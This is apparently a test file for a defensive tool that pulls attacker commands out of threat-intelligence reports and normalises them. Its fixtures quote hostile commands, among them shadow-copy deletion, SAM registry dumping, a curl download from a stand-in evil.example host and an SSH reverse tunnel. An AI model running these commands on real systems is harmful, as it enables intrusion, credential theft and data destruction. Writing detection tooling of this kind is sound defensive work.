import assert from 'node:assert/strict'
import { test } from 'node:test'
import { Extractor, artifactKey, detectQuery, isTradecraftSection } from '../src/engine/extract.ts'
import { anchors, shape } from '../src/engine/shape.ts'
import { parseReport } from '../src/pipeline/report.ts'

const extractor = new Extractor(['certutil.exe', 'rundll32.exe', 'windows', 'loader', 'procdump.exe', 'cmd.exe', 'node.exe'])
const from = (html: string) => extractor.extract(parseReport(html).blocks).map(a => `${a.kind}:${a.raw}`)

test('reads commands from code, emphasis, tables and prose', () => {
  assert.deepEqual(from('<p>They ran <code>certutil -f -addstore ca x.cer</code>.</p>'), ['command:certutil -f -addstore ca x.cer'])
  assert.deepEqual(from('<p>They ran <em>netsh wlan show profile</em>.</p>'), ['command:netsh wlan show profile'])
  assert.deepEqual(from('<table><tr><td>vssadmin delete shadows /all</td></tr></table>'), ['command:vssadmin delete shadows /all'])
  assert.deepEqual(from('<p>The loader called rundll32.exe payload.dll,Start before exiting the host.</p>'), ['command:rundll32.exe payload.dll,Start'])
})

test('does not read ordinary phrases as commands', () => {
  for (const phrase of ['Windows PowerShell', 'Loader campaign', 'AWS secrets', 'PowerShell script', 'net new customers', 'curl -s', 'ps aux', 'SSH access preparation.']) {
    assert.deepEqual(from(`<p><strong>${phrase}</strong></p>`), [], phrase)
  }
})

test('ignores defender advice, including nested sections', () => {
  const html = '<h2>Mitigations</h2><h3>Windows hosts</h3><p><code>reg add HKLM\\Software\\Policies\\X /v A /d 1</code></p><h2>Execution</h2><p><code>reg save HKLM\\SAM c:\\temp\\sam</code></p>'
  assert.deepEqual(from(html), ['command:reg save HKLM\\SAM c:\\temp\\sam'])
  assert.equal(isTradecraftSection('Hunting queries'), false)
  assert.equal(isTradecraftSection('Lateral movement'), true)
})

test('cites published queries and never mines them', () => {
  const html = '<h2>Activity</h2><p>Find certificate changes</p><pre>DeviceProcessEvents\n| where ProcessCommandLine has "certutil -addstore root"</pre>'
  const report = parseReport(html)
  assert.deepEqual(report.queries, [{ language: 'KQL', title: 'Find certificate changes', tables: ['DeviceProcessEvents'] }])
  assert.deepEqual(extractor.extract(report.blocks), [])
  assert.equal(detectQuery('rule Evil {\n strings: $a = "x"\n condition: $a\n}'), 'YARA')
  assert.equal(detectQuery('certutil -decode a b'), null)
})

test('undoes defanging and marks shortened commands', () => {
  const [artifact] = extractor.extract([{ text: 'curl -o C:\\Users\\Public\\a.exe hxxps://evil[.]example/a', form: 'code', heading: '' }])
  assert.equal(artifact?.raw, 'curl -o C:\\Users\\Public\\a.exe https://evil.example/a')
  const [short] = extractor.extract([{ text: 'schtasks /create /tn Updater /tr \u2026', form: 'code', heading: '' }])
  assert.equal(short?.truncated, true)
})

test('keeps the longest quotation of a repeated command', () => {
  assert.deepEqual(from('<p><code>certutil -f -addstore</code> and <code>certutil -f -addstore ca x.cer</code></p>'), ['command:certutil -f -addstore ca x.cer'])
})

test('identity ignores what an operator changes between victims', () => {
  const key = (raw: string) => artifactKey({ kind: 'command', raw })
  assert.equal(key('powershell -ep bypass -File $env:TEMP\\eRJGv.ps1'), key('PowerShell -ep bypass -File "$env:TEMP\\VJksAkfp.ps1"'))
  assert.equal(key('curl http://198.51.100.7:8080/a'), key('curl https://203.0.113.9/b'))
  assert.notEqual(key('certutil -addstore ca x.cer'), key('certutil -addstore root x.cer'))
  assert.equal(shape('C:\\Users\\bob\\AppData\\OneDrive.exe'), 'c:\\users\\*\\appdata\\onedrive.exe')
  assert.ok(anchors('certutil -f -Enterprise -addstore ca C:\\Users\\bob\\a.cer').includes('-addstore'))
})

test('leaves out search syntax, format strings and script plumbing', () => {
  for (const text of ['processcmdline:("nodejs\\\\node.exe" AND "x\\cli.js")', 'rundll32.exe %s,%s', '$csvOut += (New-Object psobject -Property $fileData)', 'Get-ChildItem -LiteralPath $Path -Filter *.sam | foreach {']) {
    assert.deepEqual(from(`<pre>${text}</pre>`), [], text)
  }
})

test('one behaviour keeps one identity however its program is written', () => {
  const key = (raw: string) => artifactKey({ kind: 'command', raw })
  assert.equal(key('"C:\\Windows\\System32\\nltest.exe" /domain_trusts'), key('nltest /domain_trusts'))
  assert.equal(key('net view REDACTED /all'), key('net.exe view <host> /all'))
})

test('restores commands that Cloudflare masked as mail addresses', () => {
  const mask = (text: string) => [0x42, ...[...text].map(char => char.charCodeAt(0) ^ 0x42)].map(byte => byte.toString(16).padStart(2, '0')).join('')
  assert.deepEqual(from(`<pre>ssh <a class="__cf_email__" data-cfemail="${mask('root@198.51.100.7')}">[email&#160;protected]</a> -R *:10400 -p22</pre>`), ['command:ssh root@198.51.100.7 -R *:10400 -p22'])
})

test('the rest of the report settles the platform of a shared tool', () => {
  const ssh = 'ssh root@198.51.100.7 -R *:10400 -p22'
  const platform = (other: string) => extractor.extract(parseReport(`<pre>${ssh}</pre><pre>${other}</pre>`).blocks).find(a => a.raw === ssh)?.platform
  assert.equal(platform('vssadmin delete shadows /all'), 'windows')
  assert.equal(platform('systemctl enable backdoor.service'), 'linux')
})

test('pasted lines that are plainly commands are tested, and prose is not', async () => {
  const { findCommands } = await import('../src/engine/pasted.ts')
  const extractor = new Extractor(['certutil.exe', 'net.exe', 'whoami.exe'])
  const raws = (text: string) => findCommands(extractor, text).map(artifact => artifact.raw)
  assert.deepEqual(raws('hello world this is text\nFind the file and open it.\nnet income rose this year\nset the policy'), [])
  assert.deepEqual(raws('whoami /all\nC:\\Users\\bob> ipconfig /all\nevil.exe --go 1'), ['whoami /all', 'ipconfig /all', 'evil.exe --go 1'])
})
